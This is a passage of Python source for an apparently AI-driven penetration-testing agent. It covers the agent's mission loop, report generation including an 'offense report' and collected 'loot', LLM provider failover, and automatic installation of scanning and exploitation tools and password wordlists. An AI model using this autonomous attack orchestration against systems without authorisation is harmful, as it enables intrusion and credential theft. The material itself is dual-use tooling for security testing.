        if not fn:
            return ""
        if not have(name) and not ensure_tool(name):
            self.log(f"سر، {name} دستیاب نہیں، skip۔", "warn")
            return ""
        self.log(f"▶ {name} → {url}", "cmd")
        self.say("run", "cmd", tool=name)
        items = fn(self.ctx(), url) or []
        n = self.absorb_items(items, name)
        self.say("done", "ok", tool=name)
        return json.dumps(items[:20], ensure_ascii=False)

    def execute(self, act):
        if act == "finish":
            return None
        typ, name, arg = act["type"], act["name"], act.get("arg")
        key = action_key(act)
        if key in self.used:
            return None
        self.used.add(key)
        self.queued.discard(key)
        if act.get("phase"):
            self.phase = act["phase"]
        tid = self.app.new_task(f"{typ}:{name}")
        self.app.task_msg(tid, "running")
        out = ""
        try:
            if typ == "builtin":
                fn = getattr(self, f"b_{name}", None)
                if fn:
                    fn(arg if arg is not None else self.arg_for(name))
            elif typ == "tool":
                out = self.run_tool_capture(name, arg or self.target, tid)
            if out:
                self.record(out, name)
                self.parse_output(name, out, arg or self.target)
            self.app.task_msg(tid, "done")
        except Exception as e:
            self.log(f"سر، {name} مسئلہ: {e}", "err")
            self.app.task_msg(tid, "fail")
        try:
            self.chain_hints()
        except Exception:
            pass
        return out

    # ---------------------------------------------------------- run
    def run(self):
        try:
            self.load_memory()
            if self.memory.get("ids"):
                self.say("memory", "info")
            self.say("start", "hl", t=self.target, k=self.kind.upper())
            self.say("objective", "info", o=self.objective or self.target)
            self.app.begin_mission(self)
            self.build_plan()
            if self.app.hacker_mode:
                # FIX: operator crash ho to mission/report na mare
                try:
                    operator_drive(self)
                except Exception as e:
                    self.log(f"سر، operator مسئلہ: {e}", "err")
                    clog(f"operator {self.target}: {e}")
                return
            steps = stall = last_n = 0
            try:
                while (not self.stop and steps < self.max_steps
                       and (time.time() - self.t0) < self.max_time):
                    if self.app.ai_stop:
                        self.stop = True
                        break
                    steps += 1
                    self.step = steps
                    act = None
                    while self.plan:
                        cand = self.plan.pop(0)
                        if action_key(cand) in self.used:
                            continue
                        act = cand
                        break
                    if act is None:
                        act = self.ai_decide()
                    if act is None:
                        if not self.plan:
                            break
                        continue
                    if act == "finish":
                        self.log("سر، ایجنٹ نے کہا کام مکمل۔", "ok")
                        break
                    self.execute(act)
                    self.expand_surface()
                    self.maybe_verify()
                    if len(self.findings) > last_n:
                        last_n, stall = len(self.findings), 0
                    else:
                        stall += 1
                    if stall > 30 and not self.plan:
                        break
            except Exception as e:
                self.log(f"سر، mission مسئلہ: {e}", "err")
                clog(f"mission {self.target}: {e}")
        finally:
            try:
                self.finish()
            except Exception as e:
                clog(f"finish {self.target}: {e}")

    def summary_text(self):
        if self.app.ai_ready():
            try:
                _, out = self.app.llm.complete(
                    [{"role": "system", "content": "Write a 4 line executive summary in "
                                                   "Hinglish (Roman) for a pentest report."},
                     {"role": "user", "content": f"target {self.target} risk {self.risk}/100 "
                                                 f"findings {len(self.findings)}"}], 120, 0.2)
                return out
            except Exception:
                pass
        return (f"Risk {self.risk}/100 with {len(self.findings)} findings across "
                f"{len(self.surface)} hosts.")

    def write_reports(self):
        stamp = self.scan_id
        (REPORTS_DIR / f"agent_{stamp}.txt").write_text(report_txt(self, self.app.username),
                                                        encoding="utf-8")
        (REPORTS_DIR / f"agent_{stamp}.json").write_text(report_json(self, self.app.username),
                                                         encoding="utf-8")
        (REPORTS_DIR / f"agent_{stamp}.sarif").write_text(report_sarif(self), encoding="utf-8")
        hp = REPORTS_DIR / f"agent_{stamp}.html"
        hp.write_text(report_html(self, self.app.username, self.summary_text()),
                      encoding="utf-8")
        self.say("report_ok", "ok", p=str(hp))
        return hp

    def write_offense_report(self):
        try:
            self.evid_dir.mkdir(parents=True, exist_ok=True)
            md = [f"# Offense report — {self.target}",
                  f"_{now_stamp()} · {self.app.username}_",
                  f"**Risk {self.risk}/100** · WAF: {self.waf or 'none'}", "",
                  "## Chains", "",
                  *([f"- {c['desc']}" for c in self.chain_plan] or ["- none"]), "",
                  "## Findings"]
            for f in sorted(self.findings, key=lambda x: -x.score):
                md += [f"### [{f.sev.upper()}] {f.title} (CVSS {f.score})", f"- {f.url}",
                       f"- CWE {f.cwe or '-'}", f"- fix: {f.fix or '-'}"]
                if f.poc:
                    md += ["```", f.poc, "```"]
                if f.evidence:
                    md += ["```", f.evidence[:1200], "```"]
                md.append("")
            p = self.evid_dir / "OFFENSE.md"
            p.write_text("\n".join(md), encoding="utf-8")
            (self.evid_dir / "OFFENSE.json").write_text(json.dumps(
                {"target": self.target, "risk": self.risk, "waf": self.waf,
                 "chains": self.chain_plan, "loot": self.loot,
                 "findings": [f.to_dict() for f in self.findings]}, indent=2),
                encoding="utf-8")
            self.log(f"📕 offense report: {p}", "ok")
            return p
        except Exception as e:
            self.log(f"offense report: {e}", "warn")
            return None

    def finish(self):
        self.save_memory()
        self.app.end_mission(self)
        try:
            self.write_reports()
            self.write_offense_report()
        except Exception as e:
            self.log(f"سر، رپورٹ مسئلہ: {e}", "warn")
        self.say("finished", "ok")


# ============================================================ reports
def report_txt(m, operator):
    lines = ["=" * 74, f"{APP_NAME}  v{VERSION}  — MISSION REPORT", f"Engine: {ENGINE}",
             "=" * 74, f"Operator : {operator}", f"Target   : {m.target} ({m.kind})",
             f"Objective: {m.objective or '-'}", f"Profile  : {m.profile}   Depth: {m.depth}",
             f"WAF      : {m.waf or '-'}",
             f"Steps    : {m.step}   Elapsed: {int(time.time() - m.t0)}s",
             f"Surface  : {len(m.surface)} hosts",
             f"Risk     : {m.risk}/100   Findings: {len(m.findings)}", "=" * 74, "",
             "CHAINS", "-" * 74]
    lines += [f"- {c['desc']}" for c in m.chain_plan] or ["- none"]
    lines += ["", "FINDINGS", "-" * 74]
    for f in sorted(m.findings, key=lambda x: SEV_ORDER.index(x.sev)):
        lines += [f"[{f.sev.upper()}] {f.title}  (CVSS {f.score})", f"  url   : {f.url}",
                  f"  conf  : {f.conf:.2f}  verified={f.verified}  state={f.state}",
                  f"  detail: {f.detail}"]
        if f.cwe:
            lines.append(f"  cwe   : {f.cwe}")
        if f.fix:
            lines.append(f"  fix   : {f.fix}")
        if f.poc:
            lines.append(f"  poc   : {f.poc}")
        if f.evidence:
            lines.append(f"  evid  : {f.evidence[:400]}")
        lines.append("")
    if m.loot:
        lines += ["-" * 74, "LOOT", "-" * 74]
        for k, v in m.loot.items():
            for it in v:
                lines.append(f"[{k}] {it['key']} → {it['val'][:140]}")
    lines += ["-" * 74, WATERMARK, COPYRIGHT]
    return "\n".join(lines)


def report_json(m, operator):
    return json.dumps({"tool": APP_NAME, "version": VERSION, "engine": ENGINE,
                       "operator": operator, "target": m.target, "kind": m.kind,
                       "objective": m.objective, "profile": m.profile, "depth": m.depth,
                       "risk": m.risk, "waf": m.waf, "surface": sorted(m.surface),
                       "chains": m.chain_plan, "loot": m.loot,
                       "started": datetime.fromtimestamp(m.t0).isoformat(),
                       "finished": datetime.now().isoformat(),
                       "findings": [f.to_dict() for f in m.findings],
                       "evidence_dir": str(m.evid_dir)}, indent=2)


def report_sarif(m):
    rules, results = [], []
    for f in m.findings:
        rules.append({"id": f.id, "name": slug(f.title),
                      "shortDescription": {"text": f.title},
                      "helpUri": f.refs[0] if f.refs else "",
                      "properties": {"cvss": f.score, "cwe": f.cwe}})
        results.append({"ruleId": f.id,
                        "level": {"critical": "error", "high": "error", "medium": "warning",
                                  "low": "note", "info": "note"}.get(f.sev, "note"),
                        "message": {"text": f"{f.title} — {f.detail}"},
                        "locations": [{"physicalLocation": {
                            "artifactLocation": {"uri": f.url}}}]})
    return json.dumps({"version": "2.1.0",
                       "$schema": "https://json.schemastore.org/sarif-2.1.0.json",
                       "runs": [{"tool": {"driver": {"name": APP_NAME, "rules": rules}},
                                 "results": results}]}, indent=2)


def report_html(m, operator, summary):
    def esc(x):
        return html.escape(str(x or ""))

    rows = []
    for f in sorted(m.findings, key=lambda x: SEV_ORDER.index(x.sev)):
        rows.append(f"""<tr>
<td><span class="pill {f.sev}">{f.sev.upper()}</span><br><b>{f.score}</b></td>
<td><b>{esc(f.title)}</b><br><small>{esc(f.detail)}</small>
{('<br><code>' + esc(f.cwe) + '</code>') if f.cwe else ''}
{('<br><i>fix: ' + esc(f.fix) + '</i>') if f.fix else ''}
{('<br><b>chain:</b> ' + esc(f.chain)) if f.chain else ''}
{('<details><summary>PoC</summary><pre>' + esc(f.poc) + '</pre></details>') if f.poc else ''}
{('<details><summary>evidence</summary><pre>' + esc(f.evidence[:1500]) + '</pre></details>') if f.evidence else ''}
</td><td><small>{esc(f.url)}</small></td><td>{f.conf:.2f}{' ✔' if f.verified else ''}</td></tr>""")
    counts = {s: sum(1 for f in m.findings if f.sev == s) for s in SEV_ORDER}
    chains = "".join(f"<li>{esc(c['desc'])}</li>" for c in m.chain_plan) or "<li>none</li>"
    return f"""<!doctype html><html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>{esc(APP_NAME)} — {esc(m.target)}</title><style>
body{{background:#03070f;color:#d8ecff;font-family:system-ui,sans-serif;margin:0;padding:18px}}
h1{{color:#00e5ff;margin:0 0 4px;font-size:22px}} .sub{{color:#5f7c9c;margin-bottom:14px}}
.meta{{background:#07121f;border:1px solid #12395f;padding:12px;border-radius:8px;margin-bottom:14px}}
.big{{font-size:30px;font-weight:bold}} table{{width:100%;border-collapse:collapse}}
td,th{{border-bottom:1px solid #12395f;padding:8px;vertical-align:top;text-align:left;font-size:13px}}
th{{color:#5f7c9c;text-transform:uppercase;font-size:11px}}
.pill{{padding:2px 8px;border-radius:10px;font-size:11px;font-weight:bold;color:#03070f}}
.critical{{background:#ff2d55}} .high{{background:#ff4757}} .medium{{background:#ffa53c}}
.low{{background:#ffd24a}} .info{{background:#00a3ff}}
pre{{white-space:pre-wrap;background:#02060c;padding:8px;border-radius:6px;font-size:11px}}
code{{color:#00e5ff}} .foot{{color:#33506f;margin-top:20px;font-size:11px}}
</style></head><body>
<h1>{esc(APP_NAME)} — Mission Report</h1>
<div class="sub">{esc(ENGINE)} · v{VERSION}</div>
<div class="meta">
<div>Target: <b>{esc(m.target)}</b> ({esc(m.kind)}) · {esc(m.profile)} · {esc(m.depth)}</div>
<div>Objective: {esc(m.objective or '-')}</div>
<div>Operator: {esc(operator)} · Steps {m.step} · {int(time.time() - m.t0)}s · WAF {esc(m.waf or '-')}</div>
<div class="big" style="color:{'#22e07a' if m.risk < 30 else '#ffa53c' if m.risk < 65 else '#ff4757'}">{m.risk}/100 risk</div>
<div>critical {counts['critical']} · high {counts['high']} · medium {counts['medium']} · low {counts['low']} · info {counts['info']}</div>
</div>
<h2>Chains</h2><ul>{chains}</ul>
<h2>Summary</h2><p>{esc(summary)}</p>
<h2>Findings ({len(m.findings)})</h2>
<table><tr><th>Sev</th><th>Finding</th><th>URL</th><th>Conf</th></tr>
{''.join(rows) or '<tr><td colspan=4>No findings.</td></tr>'}</table>
<div class="foot">{esc(WATERMARK)} · {esc(COPYRIGHT)}</div></body></html>"""
# ============================================================ PART 6/6
PROVIDERS = {
 "OpenRouter": {"style": "openai", "free": True,
   "url": "https://openrouter.ai/api/v1/chat/completions",
   "models": ["deepseek/deepseek-r1:free", "meta-llama/llama-3.3-70b-instruct:free",
              "qwen/qwen2.5-72b-instruct:free", "google/gemini-2.0-flash-exp:free"],
   "docs": "https://openrouter.ai/keys"},
 "Groq": {"style": "openai", "free": True,
   "url": "https://api.groq.com/openai/v1/chat/completions",
   "models": ["openai/gpt-oss-20b", "openai/gpt-oss-120b", "qwen/qwen3.8-27b"],
   "docs": "https://console.groq.com/keys"},
 "Google Gemini": {"style": "gemini", "free": True,
   "url": "https://generativelanguage.googleapis.com/v1beta/models",
   "models": ["gemini-3.8-flash", "gemini-3.5-flash", "gemini-3.5-flash-lite"],
   "docs": "https://aistudio.google.com/app/apikey"},
 "Cerebras": {"style": "openai", "free": True,
   "url": "https://api.cerebras.ai/v1/chat/completions",
   "models": ["llama3.1-8b", "llama3.3-70b"], "docs": "https://cloud.cerebras.ai/"},
 "Together AI": {"style": "openai", "free": True,
   "url": "https://api.together.xyz/v1/chat/completions",
   "models": ["meta-llama/Llama-3.3-70B-Instruct-Turbo-Free",
              "deepseek-ai/DeepSeek-R1-Distill-Llama-70B-free"],
   "docs": "https://api.together.ai/settings/api-keys"},
 "Mistral": {"style": "openai", "free": True,
   "url": "https://api.mistral.ai/v1/chat/completions",
   "models": ["mistral-small-latest", "open-mistral-7b"],
   "docs": "https://console.mistral.ai/api-keys/"},
 "HuggingFace": {"style": "openai", "free": True,
   "url": "https://router.huggingface.co/v1/chat/completions",
   "models": ["meta-llama/Llama-3.3-70B-Instruct", "Qwen/Qwen2.5-72B-Instruct"],
   "docs": "https://huggingface.co/settings/tokens"},
 "GitHub Models": {"style": "openai", "free": True,
   "url": "https://models.inference.ai.azure.com/chat/completions",
   "models": ["gpt-4o-mini", "Llama-3.3-70B-Instruct", "Mistral-large"],
   "docs": "https://github.com/settings/tokens"},
 "Cohere": {"style": "cohere", "free": True, "url": "https://api.cohere.com/v2/chat",
   "models": ["command-r-plus-08-2024", "command-r-08-2024"],
   "docs": "https://dashboard.cohere.com/api-keys"},
 "DeepSeek": {"style": "openai", "free": False,
   "url": "https://api.deepseek.com/chat/completions",
   "models": ["deepseek-chat", "deepseek-reasoner"],
   "docs": "https://platform.deepseek.com/api_keys"},
 "xAI Grok": {"style": "openai", "free": False,
   "url": "https://api.x.ai/v1/chat/completions",
   "models": ["grok-2-latest", "grok-beta"], "docs": "https://console.x.ai/"},
 "Anthropic": {"style": "anthropic", "free": False,
   "url": "https://api.anthropic.com/v1/messages",
   "models": ["claude-3-5-sonnet-latest", "claude-3-5-haiku-latest"],
   "docs": "https://console.anthropic.com/settings/keys"},
 "Ollama (local)": {"style": "openai", "free": True,
   "url": "http://localhost:11434/v1/chat/completions",
   "models": ["llama3.2", "qwen2.5", "deepseek-r1"], "docs": "https://ollama.com/download"},
 "LM Studio (local)": {"style": "openai", "free": True,
   "url": "http://localhost:1234/v1/chat/completions", "models": ["local-model"],
   "docs": "https://lmstudio.ai/"},
 "NVIDIA NIM": {"style": "openai", "free": True,
   "url": "https://integrate.api.nvidia.com/v1/chat/completions",
   "models": ["meta/llama-3.3-70b-instruct"], "docs": "https://build.nvidia.com/"},
 "SambaNova": {"style": "openai", "free": True,
   "url": "https://api.sambanova.ai/v1/chat/completions",
   "models": ["Meta-Llama-3.3-70B-Instruct"], "docs": "https://cloud.sambanova.ai/apis"},
 "Fireworks": {"style": "openai", "free": True,
   "url": "https://api.fireworks.ai/inference/v1/chat/completions",
   "models": ["accounts/fireworks/models/llama-v3p3-70b-instruct"],
   "docs": "https://fireworks.ai/account/api-keys"},
 "Hyperbolic": {"style": "openai", "free": True,
   "url": "https://api.hyperbolic.xyz/v1/chat/completions",
   "models": ["meta-llama/Llama-3.3-70B-Instruct"],
   "docs": "https://app.hyperbolic.xyz/settings"},
 "Novita AI": {"style": "openai", "free": True,
   "url": "https://api.novita.ai/v3/openai/chat/completions",
   "models": ["meta-llama/llama-3.3-70b-instruct"],
   "docs": "https://novita.ai/settings/key-management"},
 "Chutes": {"style": "openai", "free": True,
   "url": "https://llm.chutes.ai/v1/chat/completions",
   "models": ["deepseek-ai/DeepSeek-V3"], "docs": "https://chutes.ai/app/api"},
 "AI/ML API": {"style": "openai", "free": True,
   "url": "https://api.aimlapi.com/v1/chat/completions",
   "models": ["gpt-4o-mini", "meta-llama/Llama-3.3-70B-Instruct-Turbo"],
   "docs": "https://aimlapi.com/app/keys"},
 "Scaleway": {"style": "openai", "free": True,
   "url": "https://api.scaleway.ai/v1/chat/completions",
   "models": ["llama-3.3-70b-instruct"], "docs": "https://console.scaleway.com/"},
 "Moonshot": {"style": "openai", "free": True,
   "url": "https://api.moonshot.cn/v1/chat/completions",
   "models": ["moonshot-v1-8k"], "docs": "https://platform.moonshot.cn/console/api-keys"},
 "Zhipu": {"style": "openai", "free": True,
   "url": "https://open.bigmodel.cn/api/paas/v4/chat/completions",
   "models": ["glm-4-flash"], "docs": "https://open.bigmodel.cn/usercenter/apikeys"},
}


class LLM:
    def __init__(self):
        self.cool = {}
        self.rr = 0
        self.lock = threading.Lock()
        self.last_used = ""
        self.calls = 0
        self.fails = 0
        self.health = {}
        # Recent successful response time per provider (seconds).
        self.latency = {}
        self.last_error = {}

    def conf(self):
        st = load_settings()
        return st.get("providers", {}), st.get("rotation", "priority")

    def ready(self):
        p, _ = self.conf()
        out = []
        for n, c in p.items():
            if not c.get("enabled"):
                continue
            keys = c.get("keys") or ([c["key"]] if c.get("key") else [])
            if keys or n.startswith(("Ollama", "LM Studio")):
                out.append(n)
        return out

    def chain(self):
        p, mode = self.conf()
        names = self.ready()
        if mode == "round" and names:
            with self.lock:
                self.rr = (self.rr + 1) % len(names)
                names = names[self.rr:] + names[:self.rr]
        else:
            # Start with known fast providers; after a successful call, real
            # measured latency takes over and continuously reorders providers.
            fast_defaults = {
                "Groq": 1.4, "Cerebras": 1.7, "Google Gemini": 2.0,
                "SambaNova": 2.2, "Fireworks": 2.4, "Mistral": 2.6,
                "OpenRouter": 2.8, "DeepSeek": 3.0, "Together AI": 3.2,
            }
            names.sort(key=lambda n: (
                self.latency.get(n, fast_defaults.get(
                    n, 3.5 + p[n].get("priority", 99) * 0.12)),
                -self.health.get(n, 0),
                p[n].get("priority", 99)))
        now = time.time()
        return [n for n in names if self.cool.get(n, 0) < now]

    def _post(self, url, body, headers, timeout=12):
        req = urllib.request.Request(url, data=json.dumps(body).encode(),
                                     headers={"Content-Type": "application/json",
                                              "User-Agent": UA, **headers})
        try:
            with urllib.request.urlopen(req, timeout=timeout, context=ssl_ctx()) as r:
                raw = r.read().decode("utf-8", errors="replace")
                return json.loads(raw) if raw else {}
        except urllib.error.HTTPError as e:
            raw = e.read().decode("utf-8", errors="replace")
            detail = ""
            if raw:
                try:
                    payload = json.loads(raw)
                    err = payload.get("error", payload)
                    if isinstance(err, dict):
                        detail = err.get("message") or err.get("status") or ""
                    else:
                        detail = str(err)
                except Exception:
                    detail = raw[:500]
            raise RuntimeError(f"HTTP {e.code}: {detail or e.reason}") from e

    def _call(self, name, messages, max_tokens, temperature, key_override=None):
        cfg, _ = self.conf()
        rec = cfg.get(name, {})
        keys = [dec(k) for k in (rec.get("keys") or [])] or [dec(rec.get("key", ""))]
        keys = [k for k in keys if k] or [""]
        key = key_override or keys[0]
        model = rec.get("model") or PROVIDERS[name]["models"][0]

        # Migrate model IDs saved by older app versions automatically.
        legacy_models = {
            "Groq": {
                "llama-3.3-70b-versatile": "openai/gpt-oss-20b",
                "llama-3.1-8b-instant": "openai/gpt-oss-20b",
                "gemma2-9b-it": "openai/gpt-oss-20b",
                "openai/gpt-oss-120b": "openai/gpt-oss-20b",
            },
            "Google Gemini": {
                "gemini-2.0-flash": "gemini-3.8-flash",
                "gemini-1.5-flash": "gemini-3.8-flash",
                "gemini-1.5-flash-8b": "gemini-3.8-flash",
            },
        }
        model = legacy_models.get(name, {}).get(model, model)
        style = PROVIDERS[name]["style"]
        url = PROVIDERS[name]["url"]

        if style == "openai":
            body = {"model": model, "messages": messages, "temperature": temperature}
            if name == "Groq":
                body["max_completion_tokens"] = max_tokens
            else:
                body["max_tokens"] = max_tokens
            d = self._post(url, body, {"Authorization": f"Bearer {key}"})
            choices = d.get("choices") or []
            if not choices:
                raise RuntimeError(str(d.get("error") or "Provider returned no choices"))
            message = choices[0].get("message") or {}
            content = message.get("content", "")
            if isinstance(content, list):
                content = "\n".join(
                    str(part.get("text", "")) for part in content
                    if isinstance(part, dict)
                )
            if not isinstance(content, str) or not content.strip():
                raise RuntimeError("Provider returned an empty answer")
            return name, content

        if style == "gemini":
            system_parts = []
            contents = []
            for item in messages:
                role = item.get("role", "user")
                text_value = item.get("content", "")
                if not isinstance(text_value, str):
                    text_value = str(text_value)
                if not text_value:
                    continue
                if role == "system":
                    system_parts.append(text_value)
                    continue
                gemini_role = "model" if role == "assistant" else "user"
                if contents and contents[-1]["role"] == gemini_role:
                    contents[-1]["parts"][0]["text"] += "\n\n" + text_value
                else:
                    contents.append({"role": gemini_role,
                                     "parts": [{"text": text_value}]})
            if not contents:
                raise RuntimeError("No user message was provided to Gemini")
            body = {
                "contents": contents,
                "generationConfig": {
                    "maxOutputTokens": max_tokens,
                    "temperature": temperature,
                },
            }
            if system_parts:
                body["systemInstruction"] = {
                    "parts": [{"text": "\n\n".join(system_parts)}]
                }
            query = urllib.parse.urlencode({"key": key})
            model_path = urllib.parse.quote(model, safe="-._")
            d = self._post(f"{url}/{model_path}:generateContent?{query}", body, {})
            candidates = d.get("candidates") or []
            if not candidates:
                feedback = d.get("promptFeedback") or {}
                reason = feedback.get("blockReason") or "No candidate returned"
                raise RuntimeError(f"Gemini did not return an answer: {reason}")
            parts = (candidates[0].get("content") or {}).get("parts") or []
            answer = "\n".join(
                part.get("text", "") for part in parts if isinstance(part, dict)
            ).strip()
            if not answer:
                raise RuntimeError("Gemini returned an empty or blocked answer")
            return name, answer

        if style == "cohere":
            d = self._post(url, {"model": model, "messages": messages,
                                 "max_tokens": max_tokens, "temperature": temperature},
                           {"Authorization": f"Bearer {key}"})
            return name, d["message"]["content"][0]["text"]
        if style == "anthropic":
            sys_msg = " ".join(m["content"] for m in messages if m["role"] == "system")
            body = {"model": model, "max_tokens": max_tokens, "temperature": temperature,
                    "messages": [m for m in messages if m["role"] != "system"]}
            if sys_msg:
                body["system"] = sys_msg
            d = self._post(url, body, {"x-api-key": key, "anthropic-version": "2023-06-01"})
            return name, d["content"][0]["text"]
        raise RuntimeError("unknown style")

    def complete(self, messages, max_tokens=700, temperature=0.3, json_mode=False):
        order = self.chain()
        if not order:
            raise RuntimeError("no provider ready")
        last = None
        # Try up to four enabled providers in the same request. This gives
        # the 24-provider pool real failover coverage without waiting through
        # every slow/offline endpoint on each question.
        for name in order[:4]:
            cfg, _ = self.conf()
            rec = cfg.get(name, {})
            keys = [dec(k) for k in (rec.get("keys") or [])] or [dec(rec.get("key", ""))]
            keys = [k for k in keys if k] or [None]
            for key in keys[:1]:
                started = time.monotonic()
                try:
                    used, out = self._call(name, messages, max_tokens, temperature, key)
                    elapsed = max(0.05, time.monotonic() - started)
                    if out and out.strip():
                        with self.lock:
                            self.last_used = used
                            self.calls += 1
                            self.health[name] = min(50, self.health.get(name, 0) + 1)
                            old = self.latency.get(name, elapsed)
                            self.latency[name] = (old * 0.35) + (elapsed * 0.65)
                            self.last_error.pop(name, None)
                        return used, out.strip()
                    raise RuntimeError("Provider returned an empty answer")
                except Exception as e:
                    last = e
                    elapsed = max(0.05, time.monotonic() - started)
                    with self.lock:
                        self.fails += 1
                        self.health[name] = max(-50, self.health.get(name, 0) - 2)
                        self.last_error[name] = str(e)[:180]
                        # Penalize repeated slow failures in provider ordering.
                        self.latency[name] = max(
                            self.latency.get(name, elapsed), min(18.0, elapsed + 1.5))
            self.cool[name] = time.time() + 45 + random.randint(0, 15)
        raise RuntimeError(f"all providers failed ({last})")


# ============================================================ installer
ARCH = {"aarch64": "arm64", "arm64": "arm64", "armv7l": "armv7", "armv8l": "armv7",
        "x86_64": "amd64", "amd64": "amd64", "i686": "386", "i386": "386"}.get(
    platform.machine().lower(), "amd64")

TOOLS = {
 "nmap": (1, ["pkg"], ["--version"]), "masscan": (2, ["pkg"], ["--version"]),
 "whois": (1, ["pkg"], ["--version"]), "dig": (1, ["pkg"], ["-v"]),
 "curl": (1, ["pkg"], ["--version"]), "jq": (1, ["pkg"], ["--version"]),
 "sqlmap": (1, ["pip"], ["--version"]), "nuclei": (1, ["static"], ["-version"]),
 "subfinder": (1, ["static"], ["-version"]), "httpx": (1, ["static"], ["-version"]),
 "ffuf": (1, ["static"], ["-V"]), "nikto": (1, ["raw"], ["-Version"]),
 "whatweb": (1, ["gem"], ["--version"]), "wafw00f": (1, ["pip"], ["--version"]),
 "gobuster": (1, ["pkg"], ["version"]), "dalfox": (2, ["static"], ["version"]),
 "commix": (2, ["pip"], ["--version"]), "arjun": (2, ["pip"], ["--help"]),
 "enum4linux": (2, ["pkg"], ["--help"]), "nxc": (2, ["pip"], ["--version"]),
 "smbclient": (1, ["pkg"], ["--version"]),
}
TEMPLATES_REPO = "https://github.com/projectdiscovery/nuclei-templates"
WORDLIST_SRC = [
 ("https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/common.txt", "paths"),
 ("https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/raft-medium-directories.txt", "dirs"),
 ("https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/DNS/subdomains-top1million-20000.txt", "subs"),
 ("https://raw.githubusercontent.com/danielmiessler/SecLists/master/Usernames/top-usernames-shortlist.txt", "users"),
 ("https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Common-Credentials/10-million-password-list-top-10000.txt", "passwords"),
 ("https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/api/api-endpoints.txt", "api"),
 ("https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/raft-small-files.txt", "files"),
]

_slock = threading.Lock()
try:
    _pstate = json.loads(STATE_FILE.read_text(encoding="utf-8"))
except Exception:
    _pstate = {}


def _persist():
    try:
        STATE_FILE.write_text(json.dumps(_pstate, indent=2), encoding="utf-8")
    except Exception:
        pass


def verify(binary, flags=None) -> bool:
    _, p = find_tool_location(binary)
    if not p:
        return False
    for f in (flags or ["--version"]):
        try:
            r = subprocess.run([p, f], capture_output=True, text=True, timeout=12)
            if ((r.stdout or "") + (r.stderr or "")).strip():
                return True
        except Exception:
            continue
    return False


def missing(tiers=(1,)) -> list:
    return [n for n, s in TOOLS.items() if s[0] in tiers and not verify(n, s[2])]


def _download(url, dest: Path) -> bool:
    try:
        req = urllib.request.Request(url, headers={"User-Agent": UA})
        with urllib.request.urlopen(req, timeout=90, context=ssl_ctx()) as rr:
            dest.write_bytes(rr.read(90_000_000))
        return True
    except Exception:
        return False


def _gh_asset(repo, pattern):
    r = fetch(f"https://api.github.com/repos/{repo}/releases/latest", headers=GH, ttl=3600)
    for a in (r.json() or {}).get("assets", []):
        if re.search(pattern, a.get("name", ""), re.I):
            return a["browser_download_url"]
    return None


def _install_static(name, repo, asset) -> str:
    pat = asset.replace("{arch}", ARCH).replace("*", ".*")
    url = _gh_asset(repo, pat)
    if not url:
        return "no-asset"
    tmp = CACHE_DIR / Path(urllib.parse.urlparse(url).path).name
    if not _download(url, tmp):
        return "download-failed"
    try:
        if tmp.suffix == ".zip":
            with zipfile.ZipFile(tmp) as z:
                for m in z.namelist():
                    if Path(m).name == name:
                        with z.open(m) as src, open(BIN_DIR / name, "wb") as dst:
                            shutil.copyfileobj(src, dst)
                        break
        else:
            with tarfile.open(tmp) as t:
                for m in t.getmembers():
                    if Path(m.name).name == name and m.isfile():
                        with t.extractfile(m) as src, open(BIN_DIR / name, "wb") as dst:
                            shutil.copyfileobj(src, dst)
                        break
    except Exception as e:
        return f"extract:{e}"
    if not (BIN_DIR / name).exists():
        return "binary-missing"
    os.chmod(BIN_DIR / name, 0o755)
    return "ok"


def install_one(name, log=None):
    log = log or (lambda m, t="info": None)
    spec = TOOLS.get(name)
    if not spec:
        return False, "no-spec"
    if verify(name, spec[2]):
        return True, "present"
    if IS_ANDROID:
        log(f"✘ {name}: APK par binary nahi (pure fallback)", "warn")
        return False, "android"
    for ch in spec[1]:
        log(f"⚒ {name} ← {ch}", "info")
        if ch == "pip":
            res = "ok" if run(f"pip install -q --upgrade {name}", 600).code == 0 else "pip-fail"
        elif ch == "gem":
            res = "ok" if run(f"gem install {name} --no-document", 900).code == 0 else "gem-fail"
        elif ch == "pkg":
            res = "ok" if run(f"pkg install -y {name}", 900).code == 0 else "pkg-fail"
        elif ch == "raw":
            dest = BIN_DIR / "nikto"
            res = "ok" if _download("https://raw.githubusercontent.com/sullo/nikto/"
                                    "master/program/nikto.pl", dest) else "raw-fail"
            if res == "ok":
                os.chmod(dest, 0o755)
        elif ch == "static":
            repo = {"nuclei": "projectdiscovery/nuclei",
                    "subfinder": "projectdiscovery/subfinder",
                    "httpx": "projectdiscovery/httpx",
                    "dalfox": "hahwul/dalfox"}.get(name, "")
            asset = {"nuclei": "nuclei_{v}_linux_{arch}.zip",
                     "subfinder": "subfinder_{v}_linux_{arch}.zip",
                     "httpx": "httpx_{v}_linux_{arch}.zip",
                     "dalfox": "dalfox_{v}_linux_{arch}.tar.gz"}.get(name, "")
            res = _install_static(name, repo, asset) if repo else "no-repo"
        else:
            res = "unknown"
        if res == "ok" and verify(name, spec[2]):
            log(f"✔ {name} installed ({ch})", "ok")
            return True, ch
    log(f"✘ {name} fail — fallback use hoga", "warn")
    return False, "fail"


def ensure(names, workers=4, log=None):
    names = [n for n in names if n in TOOLS]
    if not names:
        return {}
    out = {}
    with ThreadPoolExecutor(max_workers=workers) as ex:
        futs = {ex.submit(install_one, n, log): n for n in names}
        for f in futs:
            try:
                out[futs[f]] = f.result()
            except Exception:
                out[futs[f]] = (False, "exc")
    return out


def ensure_missing(name) -> bool:
    if name not in TOOLS:
        return have(name)
    return install_one(name)[0]


def pull_wordlists(log=None):
    log = log or (lambda m, t="info": None)
    got = 0
    for url, name in WORDLIST_SRC:
        dest = WL_DIR / f"{name}.txt"
        if dest.exists() and dest.stat().st_size > 500:
            got += 1
            continue
        if pull_wordlist(url, name):
            got += 1
    log(f"wordlists ready: {got}/{len(WORDLIST_SRC)}", "ok" if got else "warn")
    return got


def provision(all_tiers=True, log=None, workers=4):
    log = log or (lambda m, t="info": None)
    if not online():
        log("📵 offline — provisioning skip", "warn")
        return {}
    log("📚 wordlists sync…", "hl")
    pull_wordlists(log)
    if IS_ANDROID:
